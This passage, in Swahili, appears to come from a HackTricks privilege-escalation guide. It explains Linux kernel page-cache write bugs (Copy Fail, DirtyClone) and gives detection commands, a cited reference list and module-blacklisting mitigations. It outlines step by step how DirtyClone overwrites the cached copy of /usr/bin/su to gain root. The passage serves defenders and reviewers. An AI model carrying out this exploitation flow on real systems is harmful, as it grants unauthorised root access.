- **pitisha kurasa za akiba zenye faili kama chanzo kwenye mfumo mdogo wa kernel**
- fanya mfumo mdogo **uzichukulie kama matokeo yanayoweza kuandikwa**
- anzisha uandikaji-upya mdogo unaodhibitiwa kwenye kumbukumbu

PoC ya umma ilitumia **uandishi wa baiti 4 unaorudiwa** kurekebisha `/usr/bin/su` kwenye kumbukumbu na kisha kuitekeleza.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Mfano wa njia ya ESP / XFRM + nakala ya netfilter TEE

DirtyClone (CVE-2026-43503) inaonyesha tofauti nyingine ya muundo uleule wa **kuandika kwenye root kupitia akiba ya kurasa pekee** , lakini safari hii mahali pa kuandika ni **usimbuaji fiche wa IPsec ESP** badala ya `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Mbinu muhimu ni **hatua ya kuficha asili ya metadata**:

- `splice()` huweka **ukurasa wa akiba ya kurasa wa faili usioruhusu kuandikwa** ndani ya pakiti ya ESP-in-UDP
- Upunguzaji wa awali wa DirtyFrag uliweka lebo `SKBFL_SHARED_FRAG` kwenye skb hiyo ili `esp_input()` **inakili kabla ya kusimbua**
- netfilter `TEE` hunakili pakiti kupitia `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- nakala hubakiza **rejeleo lilelile la ukurasa halisi kwenye akiba ya kurasa** lakini hupoteza `SKBFL_SHARED_FRAG`
- `esp_input()` kisha huchukulia nakala hiyo kuwa salama na kutekeleza **usimbuaji fiche wa `cbc(aes)` moja kwa moja ndani ya eneo lilelile** kwenye ukurasa unaoungwa mkono na faili

Kwa hiyo, funzo kwa wakaguzi ni pana zaidi ya CVE hii: ikiwa hatua ya kupunguza athari hutegemea **metadata ya skb/ukurasa** kuamua iwapo operesheni lazima ianze kwa kunakili, njia yoyote ya **kunakili/kutengeneza nakala inayohifadhi ukurasa msingi lakini kuondoa metadata** inaweza kufungua tena kimyakimya uwezo wa kuandika.

Mtiririko wa kawaida wa unyonyaji wa udhaifu:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)` ili kupata **`CAP_NET_ADMIN` ndani ya nafasi binafsi ya majina ya mtandao**
2. washa loopback na usakinishe **kanuni ya netfilter `TEE`** kwenye `mangle/OUTPUT`
3. sakinisha **SA za usafirishaji za XFRM ESP** kupitia `NETLINK_XFRM`
4. simba kila neno lengwa la baiti 4 katika sehemu ya `seq_hi` ya SA (mbinu ya DirtyFrag ya kuchagua neno)
5. tuma pakiti ya ESP-in-UDP iliyounganishwa ili **nakala ya TEE** ifike kwenye `esp_input()` na isimbue **moja kwa moja ndani ya eneo lilelile**
6. rudia hadi nakala ya akiba ya kurasa ya `/usr/bin/su` au programu nyingine inayohitaji ruhusa za juu iwe na msimbo unaodhibitiwa na mshambuliaji

Kwa upande wa utendaji, athari ni sawa na mfano wa `AF_ALG`: faili iliyo kwenye diski hubaki safi, lakini `execve()` hutumia **baiti zilizobadilishwa kwenye akiba ya kurasa** na kupata ufikiaji wa root.<sup>[[8]](#references)[[9]](#references)</sup>

Ukaguzi muhimu wa kubaini uwezekano wa kuathiriwa na lahaja hii:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Kupunguza uso wa mashambulizi kwa muda mfupi pia kunategemea njia mahususi hapa: kuboresha hadi kernel iliyo na `48f6a5356a33` hurekebisha njia ya nakala, ilhali kuzuia upakiaji otomatiki wa `xt_TEE` huondoa **hatua ya kuficha bendera** , na kuzuia `esp4` / `esp6` huondoa **sehemu ya usimbuaji fiche**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Kubaini uwezekano wa kuathiriwa na kutafuta dalili

Ikiwa unashuku aina hii ya hitilafu, usitegemee ukaguzi wa uadilifu wa diski pekee. Pia hakikisha:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Thamani za usanidi zilizo hapa chini hutofautisha kiolesura kinachoweza kupakiwa na kile kilichojengwa ndani ya kernel; kanuni za ujenzi wa usimbaji fiche huunganisha `CONFIG_CRYPTO_USER_API_AEAD` na `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` inaweza kupakiwa au kuondolewa kama moduli
- `CONFIG_CRYPTO_USER_API_AEAD=y`: kiolesura kimejengwa ndani ya kernel
- programu za setuid ni malengo mazuri kwa sababu kurekebisha akiba ya kurasa pekee kunaweza kutosha kubadilisha ufikiaji wa awali wa ndani kuwa ufikiaji wa root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Kupunguza uso wa mashambulizi kwa njia ya `algif_aead`

Ikiwa kiolesura kilicho hatarini kinatolewa na moduli inayoweza kupakiwa:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Ikiwa kimejengwa ndani ya kernel, baadhi ya taarifa za ufichuzi ziliripoti kuzuia njia ya uanzishaji kwa kutumia:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Aina hii ya hatua ya kupunguza athari inafaa kukumbukwa pia kwa mashambulizi mengine ya LPE za kernel: ikiwa unyonyaji wa udhaifu unategemea kiolesura fulani cha hiari, kukizima au kukiweka kwenye orodha ya vizuizi kunaweza kuvunja njia ya unyonyaji hata kabla ya kuboresha kernel kikamilifu.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [HTB Bamboo – kuteka hati inayoendeshwa na root ndani ya saraka ya PaperCut inayoweza kuandikwa na mtumiaji](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Maswali yanayoulizwa mara kwa mara kuhusu Copy Fail (CVE-2026-31431)](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Taarifa ya Openwall oss-security kuhusu CVE-2026-31431](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Marekebisho ya Linux stable: crypto: algif_aead - Rejesha utendaji wa out-of-place](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — ushauri kuhusu CVE-2026-31431](https://copy.fail/)
- [7] [Ufafanuzi wa kiufundi wa Theori / Xint](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [Hifadhi ya DirtyClone / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Kuchambua na kutumia vibaya lahaja ya Linux LPE DirtyClone (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Marekebisho ya Linux: net: skb: hifadhi `SKBFL_SHARED_FRAG` katika `__pskb_copy_fclone()` (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Hatua ya awali ya kupunguza athari kwenye Linux: weka `SKBFL_SHARED_FRAG` kwa pakiti za UDP zilizounganishwa (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — ukurasa wa mwongozo wa Debian](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Hati za nyaraka za Linux Kernel](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [Uhusishaji wa programu za MIME](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Vipimo vya Shared MIME-info](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Vipimo vya Desktop Entry](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Lugha ya Kconfig](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Makefile ya Linux crypto](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: Athari ya Linux kernel AF_ALG page cache](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: Kiungo](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [Nyaraka za jenereta ya systemd](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Uhandisi wa Ugunduzi wa Linux: mbinu za kudumisha uwepo](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: TumiaAkili](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
